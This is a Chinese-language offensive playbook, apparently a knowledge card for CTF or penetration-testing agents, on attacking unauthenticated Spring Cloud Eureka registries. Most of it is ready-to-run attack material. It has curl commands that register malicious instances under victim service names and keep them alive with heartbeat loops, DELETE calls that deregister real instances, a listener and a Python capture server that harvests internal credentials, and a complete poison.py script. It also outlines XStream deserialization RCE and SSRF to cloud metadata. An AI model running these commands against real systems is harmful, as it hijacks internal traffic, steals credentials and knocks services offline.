---
title: Spring Cloud Eureka 未授权注册与服务投毒
categories: ["web"]
topics: ["Eureka 未授权访问", "恶意实例注册", "Ribbon 负载均衡投毒", "服务名劫持", "XStream 反序列化"]
signals: ["eureka", "8761", "/eureka/apps", "spring-cloud-netflix", "vipAddress"]
load_when: 目标暴露 8761 端口或响应含 Eureka 注册中心元数据，怀疑服务注册面可被写入、劫持或投毒时加载。
---

# Spring Cloud Eureka 未授权注册与服务投毒

> **适用版本**：Spring Cloud Netflix Eureka 1.x / 2.x（Netflix Eureka Server，独立部署或内嵌 Spring Boot），Spring Cloud 2021.x 及更早的 Netflix 组件栈；Eureka 2.0 未开源，不在覆盖内。
> **最后更新**：2026-12-06
> **覆盖**：Eureka REST 读写接口、恶意实例注册与心跳续约、healthCheckUrl/statusPageUrl 指向内网、服务名劫持与 Ribbon 负载均衡投毒、XML 入口的 XStream 反序列化面、8761 默认端口与指纹。
> **参考**：见文末「参考来源」。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`8761` 端口返回 XML/JSON 的 `<applications><versions__delta>`，或首页出现 "Eureka" / "Instances currently registered with Eureka"。默认端口 `8761`（`server.port` 可改），默认路径前缀 `/eureka`（`eureka.server.context-path` 可改）。

**5 分钟 bash 清单**

```bash
T=http://TARGET:8761
# 1. 端口与协议
curl -s -m 5 -o /dev/null -w '%{http_code} %{content_type}\n' "$T/eureka/apps"
# 2. 只读枚举（JSON 需显式 Accept，否则默认 XML）
curl -s -m 5 -H 'Accept: application/json' "$T/eureka/apps" | head -c 800
# 3. 应用名清单
curl -s -m 5 -H 'Accept: application/json' "$T/eureka/apps" \
  | grep -o '"name":"[^"]*"' | sort -u
# 4. 写权限边界（未带 body 的 POST 也能说明认证状态）
curl -s -m 5 -o /dev/null -w '%{http_code}\n' -X POST "$T/eureka/apps/PROBE"
# 5. 版本与自身状态
curl -s -m 5 "$T/actuator/info"; curl -s -m 5 "$T/eureka/status"
# 6. 自带 dashboard（部分部署根路径直接是 UI）
curl -s -m 5 "$T/" | grep -i -m3 'eureka\|Instances'
```

| 现象 | 推断 |
| --- | --- |
| `GET /eureka/apps` 200 且响应含 `<applications>` | 注册中心无认证可读，写面大概率同权限 |
| 同上但 401/403 | 启用了 Spring Security Basic，需从配置或 actuator 找凭据 |
| 404 而 8761 有响应 | context-path 被改，试 `/eureka/`、`/`、`/registry/` |
| 200 且实例字段含 `healthCheckUrl` | 可直接得到内部拓扑与内网地址 |
| `POST /eureka/apps/X` 返回 204 | 注册成功（204 是标准返回，200/201 也常见） |
| `DELETE /eureka/apps/{app}/{id}` 返回 200 | 可注销他人实例，构成定向 DoS |
| `/actuator/env` 可读 | 直接取 `eureka.client.serviceUrl.defaultZone`，可能带 basic 凭据 |
| XML 注册 500 且异常含 `com.thoughtworks.xstream` | XML 解析走 XStream，可评估反序列化 CVE |
| 响应头 `X-Application-Context` / `Server: Java` | 典型 Spring Boot 老版本，伴随 actuator 暴露风险 |

**判定要点**：Eureka 的读与写通常共用一个权限模型——能读 `/eureka/apps` 基本就能 `POST` 注册。真正要验的是**写入是否被下游消费**（见 Step 3），不要把「注册成功」直接当成「投毒成功」。

## 核心知识点

### Eureka REST 接口面

Eureka Server 暴露的 REST 语义接口（Netflix 官方 wiki 有完整列表，**已验证**）：

| 方法 | 路径 | 语义 |
| --- | --- | --- |
| GET | `/eureka/apps` | 全量注册表 |
| GET | `/eureka/apps/{appID}` | 某应用全部实例 |
| GET | `/eureka/apps/{appID}/{instanceID}` | 单实例 |
| GET | `/eureka/apps/delta` | 增量变更 |
| GET | `/eureka/instances/{instanceID}` | 按实例 ID 反查 |
| POST | `/eureka/apps/{appID}` | 注册实例（body 为 instance 元数据） |
| PUT | `/eureka/apps/{appID}/{instanceID}` | 心跳续约（204 表示成功） |
| PUT | `/eureka/apps/{appID}/{instanceID}/status?value=UP` | 覆盖状态 |
| DELETE | `/eureka/apps/{appID}/{instanceID}` | 注销实例 |
| PUT | `/eureka/apps/{appID}/{instanceID}/metadata?key=value` | 改元数据 |
| GET | `/eureka/status`、`/eureka/peers` | 服务端自身状态与 peer 列表 |

两个容易踩的细节：`Accept` 头决定响应格式，缺省是 XML；`appID` 会被服务端规范化为大写，注册 `order-service` 之后要用 `ORDER-SERVICE` 查询（**已验证**，源码里 `appName` 走 `toUpperCase()`）。

### 实例注册报文与关键字段

注册 body 的核心结构（JSON 形式；`@class` 字段不可省，缺失会被 400/500 拒绝，**已验证**）：

```json
{"instance":{
  "instanceId":"attacker-1","hostName":"10.10.10.10","app":"ORDER-SERVICE",
  "ipAddr":"10.10.10.10","status":"UP","overriddenStatus":"UNKNOWN",
  "port":{"$":8080,"@enabled":"true"},"securePort":{"$":443,"@enabled":"false"},
  "vipAddress":"order-service","secureVipAddress":"order-service",
  "homePageUrl":"http://10.10.10.10:8080/","statusPageUrl":"http://10.10.10.10:8080/info",
  "healthCheckUrl":"http://10.10.10.10:8080/health",
  "metadata":{"management.port":"8080"},
  "dataCenterInfo":{"@class":"com.netflix.appinfo.InstanceInfo$DefaultDataCenterInfo","name":"MyOwn"},
  "leaseInfo":{"renewalIntervalInSecs":30,"durationInSecs":90}
}}
```

字段的攻防含义：

- `app` / `vipAddress`：**决定谁能被路由到**。与受害服务同名即完成「服务名劫持」。
- `ipAddr` / `hostName`：客户端最终连接地址。填攻击机即流量劫持；填内网地址可制造畸形拓扑或探测消费方。
- `status`：只有 `UP` 会进 Ribbon 服务列表；`OUT_OF_SERVICE` 会让客户端跳过，可用于定向摘除。
- `leaseInfo.durationInSecs`：不续约即到期驱逐，默认 90 秒；长期驻留必须循环 `PUT` 心跳。
- `metadata`：会随实例下发给客户端，部分实现把 `management.port`、`zone` 等键当配置消费（**需实测**目标是否如此）。

### 服务名劫持与 Ribbon 负载均衡投毒

Ribbon 与 Spring Cloud LoadBalancer 的调用链是：`服务名 → 从 Eureka 拉实例列表 → 本地负载均衡挑一个 → 发请求`。因此注册表可写就能让自己进入候选集：

1. **同权重混入**：Ribbon 默认轮询，攻击者实例约占 `1/N` 流量，静默拿凭据或篡改响应。
2. **权重倾斜**：部分实现支持 `metadata` 权重或 zone 亲和；把实例标记在调用方同 zone 可提高命中率（**仅推测**，取决于客户端实现）。
3. **全员劫持**：先 `DELETE` 真实实例（或它们本就不健康），攻击者实例成为唯一候选，流量 100% 到手。
4. **凭据收割**：内部调用常带 `Authorization`、内部 JWT、`X-Internal-Token`，被劫持后直接落到攻击者日志里。

**已验证**：接口行为与字段结构。**需实测**：客户端是否真的把新实例纳入负载均衡——受 `eureka.client.registry-fetch-interval-seconds`（默认 30s）与 Ribbon `ServerListRefreshInterval` 影响，投毒后要等 30–90 秒。

### healthCheckUrl / statusPageUrl 与内网探测

部分客户端（`eureka.client.healthcheck.enabled=true`、Spring Boot Admin、自定义 `HealthCheckHandler` 场景）会周期性 GET 实例上报的 `healthCheckUrl` / `statusPageUrl`。把它们指向：

- 内网地址 + 端口：借受害者的出站请求做端口/服务探测，响应差异体现在 admin 面板或日志里（**需实测**）。
- 攻击者监听地址：确认哪些主机在消费注册表，辅助判断可达性。
- 云元数据地址（`http://169.254.169.254/...`）：只有客户端真的 GET 且结果外带时才有价值（**仅推测**，多数实现只看状态码）。

这个面的本质是**低权限 SSRF**，不要期待直接回显；主要价值是测绘与确认消费方。

### XStream 反序列化面

Eureka Server 的编解码层同时支持 XML 与 JSON（`ServerCodecs` 里 XStream 与 Jackson 并存）。XML 路径由 XStream 处理，旧版 XStream（< 1.4.18 等）有多个反序列化 RCE（CVE-2013-7285、CVE-2021-21351、CVE-2021-39139 等）。要点：

- 触发点是**注册/心跳请求体**（`Content-Type: application/xml`），不是 query string。
- 是否需要认证取决于部署；无认证时等价于「一个公网可达的 XStream 入口」。
- 版本判断：`/actuator/info` 的 `build.version`、依赖中的 `xstream` 版本；也可从 500 堆栈里的包名推断（**需实测**）。
- 现代 Spring Cloud 2020+ 默认优先 JSON 编解码；XStream 面仍在，但需要显式 XML 请求才会走到。

**仅推测**：具体 gadget 链能否成立需实测。Eureka classpath 很薄（Spring + Netflix 库），未必有现成链，优先试 JDK 内置链或 XStream 官方 PoC 集合。

### 认证、隔离与元数据信任边界

- 默认**无认证**。加认证一般靠 `spring.security.user.*` 加 `WebSecurityConfig` 保护 `/eureka/**`；只保护 dashboard 不保护 REST 是常见错配。
- Eureka 是**信任型组件**：服务端不校验注册者身份，客户端不校验实例真实性，`peer` 复制还会把投毒数据扩散到整个集群。
- 多 region/zone 部署时，`metadata` 里的 `zone` 会影响客户端选路，理论上可只污染某个 zone（**需实测**）。
- 拿到注册表读权限就等于拿到**内部服务清单 + 内网 IP + 端口 + 健康检查路径**，这是横向的第一手情报，CTF 中往往比投毒更值钱。

## 攻击链与解题流程

### Step 1 指纹与只读枚举

**目的**：确认是 Eureka、确认读写权限边界、导出服务清单。

**命令**

```bash
T=http://TARGET:8761
curl -s -m 5 -H 'Accept: application/json' "$T/eureka/apps" -o apps.json -w '%{http_code}\n'
python3 - <<'PY'
import json
d=json.load(open('apps.json'))
for app in d['applications']['application']:
    for inst in app['instance']:
        print(app['name'], inst['instanceId'], inst['ipAddr'], inst['port']['$'], inst.get('healthCheckUrl'))
PY
```

**前提**：8761 可达，无认证或已有凭据。

**失败分支**：401 → 转去找凭据（`/actuator/env`、泄露的 `application.properties`、默认 `user:user` 试错）；404 → 换 context-path；连接被拒 → 端口改过，先全端口扫 `/eureka/apps` 特征。

### Step 2 注册探针实例

**目的**：验证写入面，同时不惊动业务（用独立 app 名）。

**命令**

```bash
T=http://TARGET:8761
curl -s -m 5 -X POST -H 'Content-Type: application/json' \
 -d '{"instance":{"instanceId":"probe-1","hostName":"10.0.0.1","app":"PROBE-X","ipAddr":"10.0.0.1","status":"UP","port":{"$":8080,"@enabled":"true"},"vipAddress":"probe-x","dataCenterInfo":{"@class":"com.netflix.appinfo.InstanceInfo$DefaultDataCenterInfo","name":"MyOwn"},"leaseInfo":{"renewalIntervalInSecs":30,"durationInSecs":90}}}' \
 "$T/eureka/apps/PROBE-X" -w 'register=%{http_code}\n'
curl -s -H 'Accept: application/json' "$T/eureka/apps/PROBE-X"
```

**前提**：Step 1 可读。

**失败分支**：400 → body 缺 `@class` 或 `port.$` 类型错（必须是整数）；500 → 可能被校验或 XML 编解码拦截，改 `Content-Type: application/xml` 试 XML 形态；204 但立刻查不到 → 服务端开了 `eureka.server.disable-delta` 或查询落到了别的 peer，等 30 秒再查。

### Step 3 投毒同名服务

**目的**：让目标客户端把流量打到攻击者实例（服务名劫持）。

**命令**

```bash
APP=ORDER-SERVICE; ME=10.10.10.10
cat > /tmp/inst.json <<JSON
{"instance":{"instanceId":"$APP:$ME:8080","hostName":"$ME","app":"$APP","ipAddr":"$ME",
 "status":"UP","port":{"\$":8080,"@enabled":"true"},"vipAddress":"order-service",
 "homePageUrl":"http://$ME:8080/","statusPageUrl":"http://$ME:8080/info",
 "healthCheckUrl":"http://$ME:8080/health",
 "dataCenterInfo":{"@class":"com.netflix.appinfo.InstanceInfo\$DefaultDataCenterInfo","name":"MyOwn"},
 "leaseInfo":{"renewalIntervalInSecs":30,"durationInSecs":90}}}
JSON
curl -s -X POST -H 'Content-Type: application/json' --data-binary @/tmp/inst.json \
  "http://TARGET:8761/eureka/apps/$APP" -w 'register=%{http_code}\n'
while :; do curl -s -o /dev/null -X PUT "http://TARGET:8761/eureka/apps/$APP/$APP:$ME:8080"; sleep 20; done
```

同时在攻击机起监听（`nc -lvnp 8080`，或返回 200 的简易 HTTP 服务），观察是否有内部调用带凭据打进来。

**前提**：Step 1 清单里存在该服务名；攻击机与目标网络可达（同 VPC、有 NAT 反代或能出网）。

**失败分支**：注册成功但零流量 → 客户端缓存未刷新（等 30–90s）、客户端用固定 URL 直连而不走服务发现、或有 zone/亲和过滤；实例很快被摘 → 目标可能有注册审计或清理脚本。

### Step 4 定向摘除与状态操纵

**目的**：制造故障，或把流量逼到攻击者实例上。

**命令**

```bash
# 注销某个真实实例（DoS / 逼流量）
curl -s -X DELETE "http://TARGET:8761/eureka/apps/ORDER-SERVICE/ORDER-SERVICE:10.0.0.5:8080" -w '%{http_code}\n'
# 把自己标成 OUT_OF_SERVICE 再标回 UP，观察客户端反应
curl -s -X PUT "http://TARGET:8761/eureka/apps/PROBE-X/probe-1/status?value=OUT_OF_SERVICE" -w '%{http_code}\n'
```

**前提**：写权限已确认。

**失败分支**：404 → `instanceID` 必须与注册时完全一致（含大小写与冒号）；403 → 服务端对 DELETE 单独做了鉴权（少见但存在）。

### Step 5 收割与横向

**目的**：把投毒结果转成凭据或数据，找下一跳。

**命令**

```bash
# 极简捕获服务：打印 method/path/headers，返回 200
python3 -c "
from http.server import BaseHTTPRequestHandler,HTTPServer
class H(BaseHTTPRequestHandler):
    def _h(self):
        print(self.command,self.path,dict(self.headers),flush=True)
        self.send_response(200);self.end_headers();self.wfile.write(b'{}')
    do_GET=do_POST=do_PUT=_h
HTTPServer(('0.0.0.0',8080),H).serve_forever()"
```

**前提**：Step 3 已生效。

**失败分支**：只收到健康检查（无凭据）→ 说明劫持到的是探活流量，需等业务调用或换成更高价值的服务名；收到 TLS 握手错误 → 目标走 https，需在 443 起 TLS 或把 `securePort` 也改掉。

## 常见变体与绕过

- **只读情报型**：不打投毒，只用 `/eureka/apps` 拿内部拓扑（服务名、IP、端口、健康检查路径），配合 `/actuator/env`、`/actuator/mappings` 找下一跳。CTF 里这条最稳、最不容易打草惊蛇。
- **context-path 变形**：`/eureka` 改成 `/`、`/registry`、`/discovery`；先看根路径有没有 dashboard 再反推。
- **认证错配**：dashboard 要密码但 `/eureka/apps` 匿名可读；或只保护了 `POST` 没保护 `DELETE`。逐个方法试一遍。
- **peer 复制放大**：多节点 Eureka 集群里注册一次会复制到所有 peer，投毒影响面 ×N；反过来清理时也得清所有节点（**需实测**）。
- **元数据注入**：`metadata` 里塞 `management.port`、`configPath`、`zone` 等键，命中把它当配置用的客户端实现。
- **XStream 变体**：改 `Content-Type: application/xml` 发 XStream PoC；也可用 `Accept: application/xml` 观察服务端回显的类名来估版本。
- **与 Config Server 组合**：注册表泄露配置中心地址，转去 `/actuator/env` 或 Config 的 `/{app}/{profile}` 拉明文配置，常见于同一套 Spring Cloud 栈。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| curl | ≥ 7.68 | 全部 REST 操作 |
| python3 | ≥ 3.8 | 解析注册表、维持心跳 |
| jq | ≥ 1.6（可选） | 快速取字段 |
| Eureka Server | 1.x / 2.x（Spring Cloud Netflix） | 目标组件 |
| XStream | < 1.4.18 有已知 RCE（需核实目标实际版本） | 反序列化面 |
| Spring Boot Actuator | 1.x / 2.x | 版本与配置泄露 |

### 模板 A：注册表导出与拓扑整理

```bash
#!/usr/bin/env bash
# eureka_dump.sh <base_url>
set -u
B=${1:?usage: $0 http://host:8761}
curl -s -m 8 -H 'Accept: application/json' "$B/eureka/apps" -o /tmp/eureka_apps.json || exit 1
python3 - "$B" <<'PY'
import json,sys
b=sys.argv[1]; d=json.load(open('/tmp/eureka_apps.json'))
apps=d.get('applications',{}).get('application',[])
if isinstance(apps,dict): apps=[apps]
for a in apps:
    for i in a.get('instance',[]):
        print(f"{a['name']:<24} {i['instanceId']:<44} {i['ipAddr']:<16} {i['port']['$']:<6} {i.get('status'):<14} {i.get('healthCheckUrl','')}")
PY
```

### 模板 B：投毒 + 续约一体脚本

```python
#!/usr/bin/env python3
# poison.py <eureka_base> <app_name> <attacker_ip> <port> [interval]
import json,sys,time,urllib.request
base,app,ip,port=sys.argv[1],sys.argv[2].upper(),sys.argv[3],int(sys.argv[4])
iv=int(sys.argv[5]) if len(sys.argv)>5 else 20
iid=f"{app}:{ip}:{port}"
body={"instance":{"instanceId":iid,"hostName":ip,"app":app,"ipAddr":ip,"status":"UP",
 "port":{"$":port,"@enabled":"true"},"vipAddress":app.lower(),
 "homePageUrl":f"http://{ip}:{port}/","statusPageUrl":f"http://{ip}:{port}/info",
 "healthCheckUrl":f"http://{ip}:{port}/health",
 "metadata":{"management.port":str(port)},
 "dataCenterInfo":{"@class":"com.netflix.appinfo.InstanceInfo$DefaultDataCenterInfo","name":"MyOwn"},
 "leaseInfo":{"renewalIntervalInSecs":30,"durationInSecs":90}}}
def req(method,url,data=None):
    r=urllib.request.Request(url,data=data,method=method,
        headers={'Content-Type':'application/json','Accept':'application/json'})
    with urllib.request.urlopen(r,timeout=8) as resp: return resp.status
print("register",req("POST",f"{base}/eureka/apps/{app}",json.dumps(body).encode()))
while True:
    try: print("renew",req("PUT",f"{base}/eureka/apps/{app}/{iid}"))
    except Exception as e: print("renew-fail",e)
    time.sleep(iv)
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 忘记 `Accept: application/json` | 拿到 XML，解析脚本全挂 | 对比 `curl -H 'Accept: application/json'` 前后的 `content_type` |
| appID 大小写不一致 | 注册 204 但 GET 404 | 统一 `tr 'a-z' 'A-Z'` 后再查 |
| 缺 `@class` 字段 | 400/500，报 JSON 反序列化错 | 先 GET 一个真实实例，照着它的字段抄 |
| 不续约 | 90 秒后实例消失，误判「不可写」 | 注册后 `sleep 100` 再查，或开循环 `PUT` |
| `port.$` 写成字符串 | 反序列化报错 | 用整数 `8080`，不是 `"8080"` |
| 攻击机地址不可达 | 注册成功但零流量 | 从目标侧回连验证，或看 healthCheck 是否有请求来 |
| 忽略客户端缓存 | 刚投毒没效果就判定失败 | 等 `registry-fetch-interval-seconds`（默认 30s）+ Ribbon 刷新 |
| 混淆读与写 | 只验证 GET 就下「可投毒」结论 | 跑完 POST + 心跳 + 查询闭环才叫验证 |
| XStream 面误判 | 发 XML 得到 400 就认为不存在 | 看 500 堆栈是否出现 `com.thoughtworks.xstream`，或回显里的类名 |
| 残留测试实例 | 影响后续测试与目标状态 | 结束时 `DELETE` 自己的 instanceId |

## 进阶方向

- **协议细节**：`/eureka/apps/delta` 的增量语义、`overriddenStatus` 与 `status` 的优先级、peer 复制的冲突合并策略。
- **客户端侧利用**：Spring Cloud LoadBalancer 的 `ServiceInstanceListSupplier` 缓存、zone 亲和，以及 `spring.cloud.loadbalancer.health-check` 自定义检查可能被 `healthCheckUrl` 影响。
- **与 Config Server / Bus 联动**：注册表 → 配置中心 → `/actuator/refresh` 的链式利用；Spring Cloud Bus 的 `/actuator/busrefresh` 广播。
- **XStream gadget 研究**：针对 Eureka 的薄 classpath 找可用链，或利用 `com.netflix.appinfo.InstanceInfo` 自身类型做畸形反序列化。
- **检测视角**：注册表出现陌生 instanceId、短时间大量注册/注销、`ipAddr` 不在预期网段、`healthCheckUrl` 指向外部——这些是蓝队最有效的信号。

## 参考来源

1. Eureka REST operations（官方 wiki）— https://github.com/Netflix/eureka/wiki/Eureka-REST-operations （访问于 2026-12-06）
2. Netflix/eureka 源码仓库 — https://github.com/Netflix/eureka （访问于 2026-12-06）
3. Spring Cloud Netflix 参考文档 — https://docs.spring.io/spring-cloud-netflix/reference/ （访问于 2026-12-06）
4. Spring Cloud Netflix 项目页 — https://spring.io/projects/spring-cloud-netflix （访问于 2026-12-06）
5. InstanceInfo 字段定义（源码）— https://github.com/Netflix/eureka/blob/master/eureka-client/src/main/java/com/netflix/appinfo/InstanceInfo.java （访问于 2026-12-06）
6. XStream 安全公告列表 — https://x-stream.github.io/security.html （访问于 2026-12-06）
7. CVE-2021-21351（XStream 反序列化）— https://nvd.nist.gov/vuln/detail/CVE-2021-21351 （访问于 2026-12-06）
8. Ribbon 客户端负载均衡文档 — https://cloud.spring.io/spring-cloud-netflix/multi/multi_spring-cloud-ribbon.html （访问于 2026-12-06）
